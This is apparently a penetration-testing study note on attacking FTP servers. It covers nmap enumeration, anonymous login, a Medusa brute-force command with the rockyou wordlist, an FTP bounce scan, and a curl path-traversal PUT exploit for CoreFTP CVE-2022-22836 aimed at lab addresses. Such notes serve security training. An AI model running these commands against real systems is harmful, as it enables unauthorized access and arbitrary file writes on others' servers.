---
id: 436478d4-2081-4aef-a15c-e3deee023bd3
created: 2026-06-21T19:00:48
---

# TOC
- [[#TODO Attacking FTP|Attacking FTP]]
  - [[#Enumeration|Enumeration]]
    - [[#NMAP|NMAP]]
  - [[#Misconfiguration|Misconfiguration]]
  - [[#Protocol Specific Attack|Protocol Specific Attack]]
    - [[#Brute Forcing w Medusa|Brute Forcing w Medusa]]
    - [[#FTP Bounce attack|FTP Bounce attack]]
- [[#CoreFTP (CVE-2022-22836)|CoreFTP (CVE-2022-22836)]]
  - [[#Concept of Attack|Concept of Attack]]
    - [[#CoreFTP Exploit|CoreFTP Exploit]]

# TODO Attacking FTP
- `TCP/21`

## Enumeration
### NMAP
- `nmap` `-sC` -> **ftp-anon** -> checks if FTP server allows anon login
- `-sV` -> banners (version)

## Misconfiguration
- anonymous auth (user: `anonymous`, pass: `" "`)

## Protocol Specific Attack
### Brute Forcing w Medusa
- `-u`: single user target
- `-U`: file w username list
- `-P`: file w list of pass
- `-M`: protocol
- `-h`: target hostname / IP
- `medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h 10.129.203.7 -M ftp`

### FTP Bounce attack
- uses FTP server to deliver outbound traffic to another device on network
- uses `PORT` command to trick FTP connection into running cmds & getting info from dev rather than server
- `nmap -Pn -v -n -p80 -b anon:pass@10.10.110.213 <ip>`

# CoreFTP (CVE-2022-22836)
- fot FTP srv that doesn't correctly process `HTTP PUT` req & ledas to `authenticated directory` / `path traversal` & `arbitrary file write` vuln

## Concept of Attack
- FTP uses `HTTP POST` to upload files
- CoreFTP srv allows `HTTP PUT` -> **write** to files
- [exploit](https://www.exploit-db.com/exploits/50652)
- actual process misinterprets user's i/p of path
- leads to restricted folder being bypassed

### CoreFTP Exploit
- `curl -k -X PUT -H "Host: <IP>" --basic -u <username>:<password> --data-binary "PoC." --path-as-is https://<IP>/../../../../../../whoops`

- create raw HTTP PUT req (`-X PUT`) w basic auth (`--basic -u <user>:<pass>`)

- path for file (`--path-as-is https://<ip>/<relative path>`), content (`--data-binary "PoC."`)

- Host header (`-H "Host: <IP>"`)
